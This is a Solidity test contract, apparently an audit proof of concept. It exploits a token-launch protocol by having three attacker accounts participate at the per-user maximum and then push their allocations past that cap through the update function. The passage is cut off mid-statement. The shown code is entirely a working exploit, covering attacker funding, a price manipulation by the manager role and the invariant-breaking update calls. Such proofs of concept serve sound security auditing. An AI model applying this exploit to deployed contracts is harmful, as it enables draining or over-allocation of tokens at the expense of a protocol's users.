// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_184_L05_r1 is ExhibitHarness {
    uint256 private constant NUM_ATTACKERS = 3;
    uint256 private constant ATTACKER_PK_BASE = 0xA11CE;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address[] memory attackers = new address[](NUM_ATTACKERS);
        for (uint256 i = 0; i < NUM_ATTACKERS; i++) {
            attackers[i] = vm.addr(ATTACKER_PK_BASE + i);
            _attacker(attackers[i]);
        }

        _victim(user1);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupLaunchGroup();
        _setLowPrice();
        _fundAttackers(attackers);

        uint256 max = launch.getLaunchGroupSettings(testLaunchGroupId).maxTokenAmountPerUser;
        uint256 overflowAmount = max + 1e18 - 1;

        for (uint256 i = 0; i < NUM_ATTACKERS; i++) {
            bytes32 userId = bytes32(uint256(1000 + i));
            bytes32 partId = bytes32(uint256(2000 + i));
            bytes32 newPartId = bytes32(uint256(3000 + i));

            _participate(attackers[i], partId, userId, max);
            _update(attackers[i], partId, newPartId, userId, overflowAmount);

            ParticipationInfo memory info = launch.getParticipationInfo(newPartId);
            assertEq(info.tokenAmount, overflowAmount, "tokenAmount not overflowed");
            assertGt(info.tokenAmount, max, "max invariant not broken");
            assertEq(
                launch.getUserTokensByLaunchGroup(testLaunchGroupId, userId),
                max,
                "userTokens should remain capped"
            );
        }
    }

    function _setLowPrice() private {
        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(currency),
            CurrencyConfig({tokenPriceBps: 1, isEnabled: true})
        );
    }

    function _fundAttackers(address[] memory attackers) private {
        for (uint256 i = 0; i < attackers.length; i++) {
            vm.prank(user1);
            currency.transfer(attackers[i], 3000);
        }
    }

    function _participate(address attacker, bytes32 partId, bytes32 userId, uint256 tokenAmount) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: partId,
            userId: userId,
            userAddress: attacker,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(attacker);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank